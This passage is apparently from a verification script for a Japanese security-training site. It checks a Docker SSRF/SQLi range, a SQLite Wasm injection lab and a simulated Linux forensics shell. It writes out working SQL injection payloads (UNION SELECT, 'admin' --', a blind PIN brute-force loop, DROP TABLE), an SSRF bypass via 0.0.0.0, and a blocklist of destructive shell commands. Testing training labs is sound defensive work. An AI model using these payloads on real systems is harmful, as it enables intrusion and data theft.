      if (/^\s*-\s*["']?(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:)?\d+:\d+/.test(l) && !/^\s*-\s*["']?127\.0\.0\.1:\d+:\d+/.test(l)) fail("ホストへ公開するポートが 127.0.0.1 限定ではありません: " + l.trim());
    }
    const netBlock = yml.slice(yml.indexOf("\nnetworks:\n"));
    for (const n of ["dmz", "backend"]) {
      if (!new RegExp(n + ":\\s*\\n\\s+internal:\\s*true").test(netBlock)) fail("ネットワーク " + n + " が internal: true ではありません");
    }
    const svc = (name) => {
      const a = yml.indexOf("\n  " + name + ":\n");
      const rest = yml.slice(a + 1);
      const m = rest.slice(1).search(/\n  [a-z-]+:\n|\nnetworks:\n/);
      return m < 0 ? rest : rest.slice(0, m + 1);
    };
    if (!/networks:\s*\[backend\]/.test(svc("target-internal"))) fail("target-internal が backend のみではありません");
    if (/\bports:/.test(svc("target-internal"))) fail("target-internal がホストへポートを公開しています");
    if (/backend/.test(svc("attacker"))) fail("attacker が backend に接続しています（SSRF を経由しないと内部へ届かない設計が崩れます）");
    if (/\bports:/.test(yml)) fail("ホストへ公開するポート（ports:）があります。このレンジは、公開ポートなしの設計です");
    const cs = stripC(rd(L + "docker-compose.codespaces.yml"));
    if (/target-(web|internal)/.test(cs) || /\bports:/.test(cs)) fail("codespaces 用の上書きが、攻撃対象や公開ポートを変更しています");

    // 4) devcontainer
    const dc = JSON.parse(rd(".devcontainer/real-lab/devcontainer.json"));
    if (dc.service !== "attacker") fail("devcontainer の service が attacker ではありません");
    for (const c of dc.dockerComposeFile) if (!fs.existsSync(path.resolve(ROOT, ".devcontainer/real-lab", c))) fail("devcontainer が参照する compose がありません: " + c);

    // 5) Codespaces URL と git remote の整合
    const gr = spawnSync("git", ["remote", "get-url", "origin"], { cwd: ROOT, encoding: "utf8" });
    if (gr.status === 0) {
      const mm = gr.stdout.trim().match(/github\.com[:/]([^/]+\/[^/.]+?)(?:\.git)?$/);
      if (mm && mm[1] !== REAL_LAB_REPO) fail(`Codespaces のリポジトリ(${REAL_LAB_REPO}) が git remote(${mm[1]}) と異なります`);
    }
    if (!CODESPACES_URL.startsWith("https://codespaces.new/" + REAL_LAB_REPO)) fail("Codespaces URL の形式が不正");

    // 6) docker compose config（Docker があるときだけ）
    const dk = spawnSync("docker", ["compose", "-f", path.join(ROOT, L, "docker-compose.yml"), "config", "-q"], { encoding: "utf8" });
    const dockerNote = dk.error ? "Docker 未導入のため compose config はスキップ" : dk.status === 0 ? "docker compose config OK" : (fail("docker compose config が失敗: " + dk.stderr), "docker compose config 失敗");

    // 7) PCAP 生成（python があるときだけ）→ 有効な libpcap か・DNS 持ち出しを復元して旗に一致
    let pcapNote = "python 未導入のため PCAP 生成はスキップ";
    const tmpPcap = path.join(os.tmpdir(), "secverify_exfil_check.pcap");
    for (const py of ["python3", "python"]) {
      const r = spawnSync(py, ["-I", path.join(ROOT, L, "attacker/gen_pcap.py"), tmpPcap], { encoding: "utf8" });
      if (r.status !== 0) continue;
      const buf = fs.readFileSync(tmpPcap);
      if (buf.readUInt32LE(0) !== 0xa1b2c3d4) fail("PCAP のマジックナンバーが 0xa1b2c3d4 ではありません");
      if (buf.readUInt32LE(20) !== 1) fail("PCAP のリンクタイプが Ethernet ではありません");
      let off = 24;
      const names = [];
      let packets = 0;
      while (off + 16 <= buf.length) {
        const caplen = buf.readUInt32LE(off + 8);
        const pkt = buf.subarray(off + 16, off + 16 + caplen);
        off += 16 + caplen;
        packets++;
        if (pkt.readUInt16BE(12) !== 0x0800 || pkt[23] !== 17 || pkt.readUInt16BE(36) !== 53) continue; // IPv4 / UDP / dport 53
        let p = 14 + 20 + 8 + 12;
        const labels = [];
        while (pkt[p]) {
          labels.push(pkt.subarray(p + 1, p + 1 + pkt[p]).toString("ascii"));
          p += pkt[p] + 1;
        }
        names.push(labels.join("."));
      }
      if (off !== buf.length) fail("PCAP のレコード境界が不正です");
      const parts = names.map((n) => n.match(/^(\d\d)\.([A-Za-z0-9_-]+)\.sync\.corp-update\.test$/)).filter(Boolean).sort((a, b) => a[1] - b[1]);
      const joined = parts.map((x) => x[2]).join("");
      const decoded = Buffer.from(joined.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
      if (decoded !== flags.m4) fail("PCAP の DNS 持ち出しデータから、Mission 4 の旗を復元できません");
      if (buf.includes(Buffer.from(flags.m4))) fail("PCAP に旗が平文で入っています（strings だけで読めてしまう）");
      pcapNote = `PCAP 生成 OK（${packets} パケット・マジック 0xa1b2c3d4・DNS 持ち出しから旗を復元）`;
      fs.rmSync(tmpPcap, { force: true });
      break;
    }

    // 8) 実サーバーを起動して、ミッション 1〜3 が成立することを確認（node:sqlite があるときだけ）
    let liveNote = "node:sqlite 未対応のためサーバー起動テストはスキップ";
    let hasSqlite = true;
    try {
      await import("node:sqlite");
    } catch {
      hasSqlite = false;
    }
    if (hasSqlite) {
      const portA = 19300 + Math.floor(Math.random() * 300);
      const portB = portA + 400;
      const dbp = path.join(os.tmpdir(), `secverify_range_${process.pid}.db`);
      const a = spawn(process.execPath, [path.join(ROOT, L, "target-internal/server.js")], { env: { ...process.env, PORT: String(portA) }, stdio: "ignore" });
      const b = spawn(process.execPath, ["--disable-warning=ExperimentalWarning", path.join(ROOT, L, "target-web/server.js")], { env: { ...process.env, PORT: String(portB), DB_PATH: dbp }, stdio: "ignore" });
      try {
        const base = `http://127.0.0.1:${portB}`;
        for (let i = 0; i < 40; i++) {
          try {
            await fetch(base + "/robots.txt");
            break;
          } catch {
            await new Promise((r) => setTimeout(r, 150));
          }
        }
        const t1 = await (await fetch(base + "/robots.txt")).text();
        const st = await (await fetch(base + "/internal-status")).json();
        const bak = await (await fetch(base + st.backups[0])).text();
        if (!t1.includes("/internal-status") || !bak.includes(flags.m1)) fail("Mission 1: robots.txt → /internal-status → バックアップ の経路で旗が得られません");
        const q = "zzz' UNION SELECT id,label,flag FROM secret_flags--";
        const sqli = await (await fetch(base + "/api/products?q=" + encodeURIComponent(q))).text();
        if (!sqli.includes(flags.m2)) fail("Mission 2: UNION SELECT で旗が得られません");
        const safe = await (await fetch(base + "/api/products?q=key")).text();
        if (safe.includes("FLAG{")) fail("Mission 2: 通常の検索に旗が漏れています");
        const ssrf = await fetch(base + "/api/fetch-preview", { method: "POST", body: JSON.stringify({ url: `http://0.0.0.0:${portA}/metadata/token` }) });
        if (!(await ssrf.text()).includes(flags.m3)) fail("Mission 3: SSRF で内部メタデータの旗が得られません");
        const blocked = await fetch(base + "/api/fetch-preview", { method: "POST", body: JSON.stringify({ url: `http://127.0.0.1:${portA}/metadata/token` }) });
        if (blocked.status !== 403) fail("Mission 3: localhost/127.0.0.1 の形だけの遮断が働いていません");
        liveNote = "実サーバー起動テスト OK（Mission 1〜3 が成立）";
      } catch (e) {
        fail("実サーバーの起動テストが失敗: " + e);
      } finally {
        a.kill();
        b.kill();
        await new Promise((r) => setTimeout(r, 300));
        try {
          fs.rmSync(dbp, { force: true });
        } catch {
          /* 一時ファイル。消せなくても検証結果には影響しない */
        }
      }
    }
    console.log(`  構成ファイル ${required.length} 件・実フラグ 4 件の SHA-256 が realLabData と一致・src/ に生フラグ 0 件`);
    console.log("  compose: 公開ポートなし・全ネットワーク internal・target-internal は backend のみ（attacker から直接不可）");
    console.log("  " + dockerNote);
    console.log("  " + pcapNote);
    console.log("  " + liveNote);
  }
}


// ---- SQLite Wasm 実戦ラボ（/sql-lab）: wasm 配置・CSP パス分離・実エンジンでの全ミッション成立・防御の無力化 ----
console.log("\nSQLite Wasm ラボ（/sql-lab）:");
{
  const { createRequire } = await import("node:module");
  const crypto = await import("node:crypto");
  const req = createRequire(import.meta.url);

  // 1) wasm のセルフホスト（public/wasm/sql-wasm.wasm が、パッケージの原本と一致）
  const wasmPub = path.join(ROOT, "public", "wasm", "sql-wasm.wasm");
  const wasmPkg = path.join(ROOT, "node_modules", "sql.js", "dist", "sql-wasm.wasm");
  if (!fs.existsSync(wasmPub)) fail("public/wasm/sql-wasm.wasm がありません");
  else {
    const buf = fs.readFileSync(wasmPub);
    if (buf.length < 100_000 || buf.subarray(0, 4).toString("latin1") !== "\0asm") fail("sql-wasm.wasm が WebAssembly バイナリではありません");
    if (fs.existsSync(wasmPkg) && crypto.createHash("sha256").update(buf).digest("hex") !== crypto.createHash("sha256").update(fs.readFileSync(wasmPkg)).digest("hex")) fail("public/wasm/sql-wasm.wasm が node_modules の sql.js と一致しません（バージョン更新後に再コピーしてください）");
  }

  // 2) CSP のパス分離（public/_headers）
  const hdr = fs.readFileSync(path.join(ROOT, "public", "_headers"), "utf8").replace(/\r/g, "");
  const blocks = [];
  let cur = null;
  for (const line of hdr.split("\n")) {
    if (!line.trim() || line.trim().startsWith("#")) continue;
    if (/^\S/.test(line)) {
      cur = { path: line.trim(), detach: [], csp: [] };
      blocks.push(cur);
    } else if (cur) {
      const t = line.trim();
      if (t.startsWith("! ")) cur.detach.push(t.slice(2).trim().toLowerCase());
      else if (/^content-security-policy\s*:/i.test(t)) cur.csp.push(t.replace(/^content-security-policy\s*:\s*/i, ""));
    }
  }
  const root = blocks.find((b) => b.path === "/*");
  const noUnsafeEval = (s) => !s.includes("'unsafe-eval'");
  if (!root || root.csp.length !== 1) fail("/* に Content-Security-Policy が 1 本ではありません");
  else {
    if (!noUnsafeEval(root.csp[0]) || /wasm-unsafe-eval/.test(root.csp[0])) fail("/* の CSP に 'unsafe-eval' または 'wasm-unsafe-eval' が含まれています");
    if (!root.csp[0].includes("worker-src 'self' blob:")) fail("/* の CSP から worker-src 'self' blob: が失われています");
    for (const p of ["/sql-lab", "/sql-lab/*", "/sql-lab.html"]) {
      const b = blocks.find((x) => x.path === p);
      if (!b) fail(`_headers に ${p} のブロックがありません`);
      else {
        if (!b.detach.includes("content-security-policy")) fail(`${p}: ! Content-Security-Policy（継承の解除）がありません`);
        if (b.csp.length !== 1) fail(`${p}: CSP が 1 本ではありません`);
        else {
          if (!b.csp[0].includes("'wasm-unsafe-eval'") || !noUnsafeEval(b.csp[0])) fail(`${p}: 'wasm-unsafe-eval' あり・'unsafe-eval' なし、になっていません`);
          if (b.csp[0].replace(" 'wasm-unsafe-eval'", "") !== root.csp[0]) fail(`${p}: script-src の 'wasm-unsafe-eval' 以外が /* の CSP と違います`);
        }
      }
    }
    // 学習動画（同一オリジン配信）の Cache-Control だけのブロックは許可する。CSP を上書き・解除するブロックは従来どおり禁止
    for (const b of blocks) if (!b.path.startsWith("/sql-lab") && b.path !== "/*" && (b.csp.length > 0 || b.detach.length > 0)) fail("想定外のパスに CSP 上書きがあります: " + b.path);
    if (!/(^|; )media-src 'self'(;|$)/.test(root.csp[0]) || /media-src[^;]*(\*|https?:)/.test(root.csp[0])) fail("/* の CSP の media-src が 'self' のみになっていません（学習動画は同一オリジン配信）");
  }
  const nextCfg = fs.readFileSync(path.join(ROOT, "next.config.ts"), "utf8");
  if (!/output:\s*"export"/.test(nextCfg)) fail('next.config.ts の output: "export" が失われています');
  if (/wasm-unsafe-eval/.test(nextCfg)) fail("next.config.ts の（全ページ共通の）CSP に wasm-unsafe-eval が入っています");

  // 3) sql.js が /sql-lab 以外から読まれていない（/ の初期ロードに混入しない）
  const walk = (d) => fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(path.join(d, e.name)) : [path.join(d, e.name)]));
  for (const f of walk(path.join(ROOT, "src")).filter((f) => /\.(ts|tsx)$/.test(f))) {
    const rel = path.relative(ROOT, f).replace(/\\/g, "/");
    const s = fs.readFileSync(f, "utf8");
    const heavy = /from\s+["']sql\.js["']|import\(["']sql\.js["']\)|sqliteLabEngine|data\/sqlLabData/.test(s);
    const allowed = rel.startsWith("src/components/sqllab/") || rel === "src/lib/sqliteLabEngine.ts" || rel === "src/data/sqlLabData.ts" || rel.startsWith("src/app/sql-lab/");
    if (heavy && !allowed && !/import type/.test(s.split("\n").find((l) => /sql\.js|sqliteLabEngine|sqlLabData/.test(l)) ?? "")) fail("sql.js / ラボエンジンが、/sql-lab 以外から読み込まれています: " + rel);
  }
  for (const f of walk(path.join(ROOT, "src")).filter((f) => /\.(ts|tsx)$/.test(f) && !/sqllab|sqliteLabEngine|sqlLabData|sql-lab/.test(f))) {
    for (const m of fs.readFileSync(f, "utf8").matchAll(/href=["']\/sql-lab["']|href:\s*["']\/sql-lab["']/g)) {
      void m;
      if (/<Link[^>]*href=["']\/sql-lab/.test(fs.readFileSync(f, "utf8")) && !/prefetch=\{false\}/.test(fs.readFileSync(f, "utf8"))) fail("/sql-lab への Link に prefetch={false} がありません: " + f);
    }
  }

  // 4) 本物の sql.js（node 版）に、実際のエンジンをつないで、全ミッションを成立させる
  const initSqlJs = req("sql.js");
  const SQL = await initSqlJs({ locateFile: () => wasmPub });
  const E = await import(SRC + "lib/sqliteLabEngine.ts");
  const lab = E.createLab(SQL);
  const T = () => lab.truth();
  const J = (id, ep, mode, inp) => {
    const o = lab.run(ep, mode, inp);
    return { o, ok: E.judge(id, o, inp, T()) };
  };
  if (!/^\d+\.\d+/.test(lab.version())) fail("SQLite のバージョンが取得できません");
  const master = lab.run("search", "vulnerable", ["' UNION SELECT 1, name, sql, 0 FROM sqlite_master --"]);
  for (const tname of ["users", "products", "orders", "internal_audit_secrets"]) if (!master.rows.some((r) => r[1] === tname)) fail("テーブルがありません: " + tname);
  // 通常検索は公開商品だけ
  const normal = lab.run("search", "vulnerable", ["マウス"]);
  if (normal.error || normal.rows.length !== 1) fail("通常の商品検索の結果が想定外: " + JSON.stringify(normal.rows));
  if (lab.run("search", "vulnerable", [""]).rows.some((r) => String(r[1]).includes("社外秘"))) fail("非公開商品が、通常の検索に出ています");
  // M1
  if (!J("m1", "login", "vulnerable", ["admin' --", "x"]).ok) fail("M1: admin' -- で認証バイパスが成立しません");
  if (!J("m1", "login", "vulnerable", ["' OR '1'='1' --", "x"]).ok) fail("M1: OR 1=1 でも admin 行が返るはずです");
  if (J("m1", "login", "vulnerable", ["admin", "wrong"]).ok) fail("M1: 通常の誤ログインがクリア判定になっています");
  if (J("m1", "login", "vulnerable", ["admin", T().adminPassword]).ok) fail("M1: 正規ログイン（本物のパスワード）がクリア判定になっています");
  if (J("m1", "login", "safe", ["admin' --", "x"]).ok) fail("M1: 防御モードで攻撃が成立しています");
  // M2 / M3
  if (!J("m2", "search", "vulnerable", ["' UNION SELECT 1, name, sql, 0 FROM sqlite_master --"]).ok) fail("M2: sqlite_master の偵察が成立しません");
  if (J("m2", "search", "vulnerable", ["マウス"]).ok) fail("M2: 通常検索がクリア判定になっています");
  if (J("m2", "search", "safe", ["' UNION SELECT 1, name, sql, 0 FROM sqlite_master --"]).ok) fail("M2: 防御モードで成立しています");
  if (!J("m3", "search", "vulnerable", ["' UNION SELECT id, kind, value, 0 FROM internal_audit_secrets --"]).ok) fail("M3: 隠しテーブルの奪取が成立しません");
  if (J("m3", "search", "vulnerable", ["' UNION SELECT 1, name, sql, 0 FROM sqlite_master --"]).ok) fail("M3: スキーマ偵察だけで M3 がクリア判定になっています");
  if (J("m3", "search", "safe", ["' UNION SELECT id, kind, value, 0 FROM internal_audit_secrets --"]).ok) fail("M3: 防御モードで成立しています");
  const colErr = lab.run("search", "vulnerable", ["' UNION SELECT 1, 2 --"]);
  if (!colErr.error || !/same number of result columns/i.test(colErr.error)) fail("UNION の列数不一致が、SQLite の実エラーとして返りません: " + colErr.error);
  if (!lab.run("login", "vulnerable", ["admin'", ""]).error) fail("構文エラーが、SQLite の実エラーとして返りません");
  // M4: 真偽の差だけで PIN を復元（二分探索ではなく総当たりで十分）
  let pin = "";
  for (let pos = 1; pos <= 6; pos++) {
    for (let d = 0; d <= 9; d++) {
      const r = lab.run("exists", "vulnerable", [`admin' AND SUBSTR(recovery_pin,${pos},1)='${d}' --`]);
      if (r.rows.length === 1) {
        pin += d;
        break;
      }
    }
  }
  if (!E.checkPin(pin, T())) fail("M4: ブラインド SQLi で PIN を復元できません");
  if (E.checkPin("000000", { ...T(), adminPin: "123456" })) fail("M4: 誤った PIN が通ります");
  if (lab.run("exists", "vulnerable", ["admin' AND 1=2 --"]).rows.length !== 0 || lab.run("exists", "vulnerable", ["admin' AND 1=1 --"]).rows.length !== 1) fail("M4: 真偽の応答差が出ません");
  // M5: 防御モードの無力化（実エンジン）
  const dl = lab.run("login", "safe", ["admin' --", "x"]);
  const ds = lab.run("search", "safe", ["' UNION SELECT id, kind, value, 0 FROM internal_audit_secrets --"]);
  if (dl.rows.length !== 0 || dl.error || E.judgeDefense(dl, ["admin' --", "x"]) !== "login") fail("M5: 防御モードのログインで攻撃が無力化されていません");
  if (ds.rows.length !== 0 || ds.error || E.judgeDefense(ds, ["' UNION SELECT id, kind, value, 0 FROM internal_audit_secrets --"]) !== "search") fail("M5: 防御モードの検索で攻撃が無力化されていません");
  if (!ds.sql.includes("?") || ds.sql.includes("UNION") || ds.binds.length !== 1) fail("M5: 防御モードの SQL が ? プレースホルダー + バインド値になっていません");
  if (E.judgeDefense(lab.run("login", "safe", ["alice", "x"]), ["alice", "x"]) !== null) fail("M5: 攻撃でない入力が、無力化の成功と判定されています");
  if (E.judgeDefense(lab.run("login", "vulnerable", ["admin' --", "x"]), ["admin' --", "x"]) !== null) fail("M5: 脆弱モードが、無力化の成功と判定されています");
  if ((lab.dryVulnerableCount("search", ["' UNION SELECT id, kind, value, 0 FROM internal_audit_secrets --"]) ?? 0) < 3) fail("M5: 対照実験（脆弱モードの件数）が取得できません");
  // 保護とリセット
  if (!/ラボの保護/.test(lab.run("search", "vulnerable", ["' UNION WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c) SELECT x,x,x,x FROM c --"]).error ?? "")) fail("再帰 CTE のラボ保護が働いていません");
  lab.run("search", "vulnerable", ["x'; DROP TABLE users; --"]);
  lab.resetDb();
  if (lab.run("login", "vulnerable", ["admin", T().adminPassword]).rows.length !== 1) fail("DB 初期化後に、admin が存在しません");
  lab.close();
  console.log("  wasm セルフホスト一致・CSP は /* に wasm-unsafe-eval / unsafe-eval なし、/sql-lab 系 3 パスのみ ! 解除→ 1 本・wasm-unsafe-eval あり・unsafe-eval なし");
  console.log("  実 SQLite で M1〜M5 が成立（M4 は PIN を 1 桁ずつ復元）・防御モードは 0 件に無力化・誤クリア判定なし・実エラー返却・DB 初期化 OK");
}


// ---- Linux CLI フォレンジック実験室（/cli-lab）: 模擬シェルのパイプ連携・全ミッションの証跡導出・安全性・CSP 非緩和 ----
console.log("\nLinux CLI 実験室（/cli-lab）:");
{
  const CE = await import(SRC + "lib/cliLabEngine.ts");
  const CF = await import(SRC + "data/cliLabFs.ts");
  const A = CF.ANSWERS;
  const walkSrc = (d) => fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walkSrc(path.join(d, e.name)) : [path.join(d, e.name)]));
  const newSh = () => CE.createShell(CF.buildFs());
  const sh = newSh();
  const out = (line, s = sh) => CE.runLine(s, line).lines.filter((l) => l.kind === "out").map((l) => l.text).join("\n");
  const errs = (line, s = sh) => CE.runLine(s, line).lines.filter((l) => l.kind === "err").map((l) => l.text).join("\n");
  const expectEq = (name, got, want) => {
    if (got !== want) fail(`CLI: ${name}: 期待 ${JSON.stringify(want)} / 実際 ${JSON.stringify(got)}`);
  };

  // 0) 仮想 FS の規模・主要ファイルの存在
  const vfs = CF.buildFs();
  for (const p of ["/var/log/nginx/access.log", "/var/log/auth.log", "/etc/crontab", "/etc/cron.d/sys-health", "/opt/webapp/.env", "/opt/webapp/routes/upload.js", "/var/www/html/uploads/.cache.php", "/home/deploy/.bash_history", "/tmp/.exfil_manifest.json", "/proc/net/connections", "/home/analyst/README.txt"])
    if (!vfs.has(p)) fail("仮想 FS にファイルがありません: " + p);
  const logLines = vfs.get("/var/log/nginx/access.log").content.split("\n").filter(Boolean).length;
  if (logLines < 80 || logLines > 120) fail(`access.log の行数が 80〜120 の範囲外: ${logLines}`);
  if (CF.buildFs().get("/var/log/nginx/access.log").content !== vfs.get("/var/log/nginx/access.log").content) fail("仮想 FS の生成が決定的ではありません");

  // 1) ナビ・閲覧
  expectEq("pwd", out("pwd"), "/home/analyst");
  out("cd /var/www/html/uploads");
  expectEq("cd → pwd", out("pwd"), "/var/www/html/uploads");
  if (out("ls").includes(".cache.php")) fail("ls が隠しファイルを表示しています");
  if (!out("ls -la").includes(".cache.php")) fail("ls -la が隠しファイルを表示しません");
  if (!out("ls -a").includes(".cache.php")) fail("ls -a が隠しファイルを表示しません");
  out("cd ~");
  expectEq("cd ~", out("pwd"), "/home/analyst");
  if (!errs("cd /nonexistent").includes("No such file")) fail("cd の存在しないパスのエラーがありません");
  if (!errs("cat /etc/shadow").includes("Permission denied")) fail("restricted ファイルが読めてしまいます");
  if (!errs("ls /root").includes("Permission denied")) fail("restricted ディレクトリが読めてしまいます");
  expectEq("head -n", out("head -n 2 /etc/passwd").split("\n").length, 2);
  expectEq("tail -n", out("tail -n 1 /etc/passwd"), "analyst:x:1003:1003:SOC Analyst,,,:/home/analyst:/bin/bash");
  expectEq("wc -l", out("wc -l /var/log/nginx/access.log"), `${logLines} /var/log/nginx/access.log`);
  if (!out("file /var/www/html/uploads/.cache.php").includes("PHP script")) fail("file が PHP を判定しません");
  expectEq("find -name", out('find / -name ".*php" 2>/dev/null'), A.backdoorPath);
  expectEq("find 隠しファイル -type f（uploads）", out("find /var/www/html/uploads -type f -name '.*'").split("\n").sort().join(","), "/var/www/html/uploads/.cache.php,/var/www/html/uploads/.gitkeep");
  if (!out("cat /etc/cron.d/*").includes("sys-health")) fail("グロブ（cat /etc/cron.d/*）が展開されません");

  // 2) クォートとパイプ
  expectEq("クォート付き grep -c", out('grep -c "Failed password" /var/log/auth.log'), "40");
  expectEq("grep -E", out("grep -cE 'Failed|Accepted' /var/log/auth.log"), "42");
  expectEq("grep -v -c", out("grep -vc Failed /var/log/auth.log"), String(vfs.get("/var/log/auth.log").content.split("\n").filter(Boolean).length - 40));
  expectEq("grep -i", out("grep -ic ACCEPTED /var/log/auth.log"), "2");
  if (!out("grep -n Accepted /var/log/auth.log").match(/^\d+:/m)) fail("grep -n の行番号がありません");
  expectEq("パイプ cat|grep|wc", out("cat /var/log/auth.log | grep Failed | wc -l"), "40");
  const top = out("awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -nr").split("\n");
  if (!/^\s*32 198\.51\.100\.23$/.test(top[0])) fail("IP 別集計の先頭がスキャナ（デコイ）になっていません: " + top[0]);
  if (!top.some((l) => l.trim().endsWith(A.attackerIp))) fail("IP 別集計に攻撃者が出ません");
  expectEq("cut -d -f", out("grep Failed /var/log/auth.log | cut -d' ' -f1 | sort -u"), "Dec");
  expectEq("sort -u / uniq -c", out("cut -d' ' -f6 /var/log/auth.log | sort | uniq -c | sort -nr | head -n 1").trim(), "40 Failed");
  expectEq("awk 条件", out("awk '$9==401 {print $1}' /var/log/nginx/access.log | sort -u"), "198.51.100.23");
  expectEq("awk 連想配列", out("awk '{c[$1]++} END{for(k in c) print c[k], k}' /var/log/nginx/access.log | sort -nr | head -n 1"), "32 198.51.100.23");
  expectEq("echo | base64 | base64 -d", out("echo hello | base64 | base64 -d"), "hello");
  if (!errs("echo '!!!' | base64 -d").includes("invalid input")) fail("base64 -d の不正入力エラーがありません");
  if (!out("strings /var/www/html/uploads/avatar_1024.png").includes("IHDR")) fail("strings が動きません");
  if (CE.runLine(sh, "grep -c nothing-here /etc/passwd | wc -l").lines[0].text !== "1") fail("パイプの段（grep -c | wc -l）の結果が不正");

  // 3) ミッション 1〜5 の証跡が、実際のコマンド出力から導出できる
  const accepted = out("grep Accepted /var/log/auth.log | awk '{print $11}'").split("\n");
  if (!accepted.includes(A.attackerIp)) fail("M1: auth.log の Accepted から攻撃者の IP が導出できません");
  if (!out(`grep ${A.attackerIp} /var/log/nginx/access.log | grep -c "POST /api/upload"`).match(/^1$/)) fail("M1: access.log で、攻撃者のアップロードが確認できません");
  if (!CE.judgeAnswer("m1", A.attackerIp).ok) fail("M1: 正解が通りません");
  for (const wrong of ["198.51.100.23", "192.0.2.45", "10.0.0.8", ""]) if (CE.judgeAnswer("m1", wrong).ok) fail("M1: 誤答が通っています: " + wrong);
  const bd = out('find /var/www -name "*.php"').split("\n").filter((p) => p.includes("/uploads/"));
  expectEq("M2: uploads の PHP", bd.join(","), A.backdoorPath);
  if (!out(`cat ${A.backdoorPath}`).includes("system(")) fail("M2: WebShell の中身に system() がありません");
  if (!CE.judgeAnswer("m2", A.backdoorPath).ok || CE.judgeAnswer("m2", "/var/www/html/uploads").ok || CE.judgeAnswer("m2", "/var/www/html/index.php").ok) fail("M2: 判定が不正");
  const dec = out("cat /etc/cron.d/sys-health | grep base64 | awk '{print $8}' | base64 -d");
  if (!dec.includes(A.c2Domain) || !dec.includes(A.c2Token)) fail("M3: Base64 のデコード結果から C2 が導出できません: " + dec);
  const viaHist = out("grep tee /home/deploy/.bash_history | awk '{print $9}' | base64 -d");
  if (!viaHist.includes(A.c2Domain)) fail("M3: .bash_history 経由でも導出できるはず");
  for (const ok of [A.c2Domain, A.c2Token, "https://" + A.c2Domain + ":8443/b/x", A.c2Domain.toUpperCase()]) if (!CE.judgeAnswer("m3", ok).ok) fail("M3: 正解が通りません: " + ok);
  for (const wrong of ["evil-sync.example", "example.com", "8443"]) if (CE.judgeAnswer("m3", wrong).ok) fail("M3: 誤答が通っています: " + wrong);
  expectEq("M4: jq 合計", out("jq '[.exfil[].records] | add' /tmp/.exfil_manifest.json"), String(A.exfilTotal));
  expectEq("M4: jq select", out("jq -r '.exfil[] | select(.sensitivity==\"critical\") | .target_id' /tmp/.exfil_manifest.json"), A.exfilCriticalId);
  expectEq("M4: jq length", out("jq '.exfil | length' /tmp/.exfil_manifest.json"), "3");
  expectEq("M4: jq 整形（先頭）", out("jq . /tmp/.exfil_manifest.json").split("\n")[0], "{");
  expectEq("M4: jq -c map", out("jq -c '[.exfil[] | .table]' /tmp/.exfil_manifest.json"), '["users","orders","api_keys"]');
  if (!errs("echo notjson | jq .").includes("jq: error")) fail("M4: jq の不正 JSON エラーがありません");
  if (!out("grep -c records /tmp/.exfil_manifest.json").match(/^3$/)) fail("M4: grep でも件数行が数えられるはず");
  for (const ok of [String(A.exfilTotal), "63,248", A.exfilCriticalId, A.exfilCriticalId.toLowerCase()]) if (!CE.judgeAnswer("m4", ok).ok) fail("M4: 正解が通りません: " + ok);
  for (const wrong of ["12840", "TGT-1203", "87"]) if (CE.judgeAnswer("m4", wrong).ok) fail("M4: 誤答が通っています: " + wrong);
  const sh5 = newSh();
  if (CE.judgeM5(sh5, A.c2Port, A.firstPersistence).ok) fail("M5: 調査（ss / .bash_history）なしで通っています");
  const ss = out("ss -tnp", sh5);
  if (!/198\.51\.100\.200:8443\s+users:\(\("bash"/.test(ss)) fail("M5: ss から、bash の C2 接続（:8443）が導出できません");
  if (!out("netstat -antp", sh5).includes("198.51.100.200:8443")) fail("M5: netstat からも導出できるはず");
  if (CE.judgeM5(sh5, A.c2Port, A.firstPersistence).ok) fail("M5: .bash_history を読む前に通っています");
  out("cat /home/deploy/.bash_history", sh5);
  if (!CE.judgeM5(sh5, A.c2Port, A.firstPersistence).ok) fail("M5: 調査後の正解が通りません");
  for (const [p, q] of [["443", "cron"], ["22", "cron"], ["8443", "webshell"], ["8443", "nginx"], ["8443", "env"]]) if (CE.judgeM5(sh5, p, q).ok) fail(`M5: 誤答が通っています: ${p}/${q}`);

  // 4) 安全性：eval / new Function を使わない・未対応構文は拒否・実行系はブロック・FS は不変
  const engineSrc = fs.readFileSync(path.join(ROOT, "src", "lib", "cliLabEngine.ts"), "utf8").replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
  if (/\beval\s*\(|new\s+Function\s*\(|\bFunction\s*\(|import\s*\(/.test(engineSrc)) fail("cliLabEngine.ts に eval / new Function / 動的 import が含まれています");
  const before = JSON.stringify([...sh.fs.entries()]);
  for (const bad of ["ls; rm -rf /", "cat /etc/passwd > /tmp/x", "echo `id`", "echo $(id)", "ls && ls", "cat < /etc/passwd", "ls ||", "| ls", "grep 'unterminated"]) {
    const r = CE.runLine(sh, bad);
    if (!r.lines.some((l) => l.kind === "err")) fail("未対応・不正な構文がエラーになりません: " + bad);
  }
  for (const blocked of ["rm -rf /", "bash", "curl http://x", "sudo id", "python3 -c 1", "chmod 777 /etc/passwd", "tee /tmp/x"]) if (!errs(blocked).includes("実行できません")) fail("実行系コマンドがブロックされていません: " + blocked);
  if (!errs("nosuchcmd").includes("command not found")) fail("未知のコマンドのエラーがありません");
  if (JSON.stringify([...sh.fs.entries()]) !== before) fail("コマンド実行で、仮想 FS が変化しました（読み取り専用のはず）");
  expectEq("2>/dev/null でエラー抑制", errs("cat /nope 2>/dev/null"), "");
  expectEq("history", out("history").split("\n").length > 10, true);
  // 5) Tab 補完
  const c1 = CE.complete(sh, "gr");
  if (!c1.candidates.includes("grep")) fail("コマンド名の補完が動きません");
  const c2 = CE.complete(sh, "cat /var/log/a");
  if (c2.candidates.join() !== "/var/log/auth.log") fail("パス補完が動きません: " + c2.candidates);
  const c3 = CE.complete(sh, "cat /var/www/html/up");
  if (c3.candidates.join() !== "/var/www/html/uploads/") fail("ディレクトリ補完（末尾 /）が動きません");
  if (CE.complete(sh, "ls /var/www/html/uploads/.c").candidates.join() !== "/var/www/html/uploads/.cache.php") fail("隠しファイルの補完が動きません");
  // 6) CSP を緩めていない・重いコードを / へ混入させない
  const hdr2 = fs.readFileSync(path.join(ROOT, "public", "_headers"), "utf8");
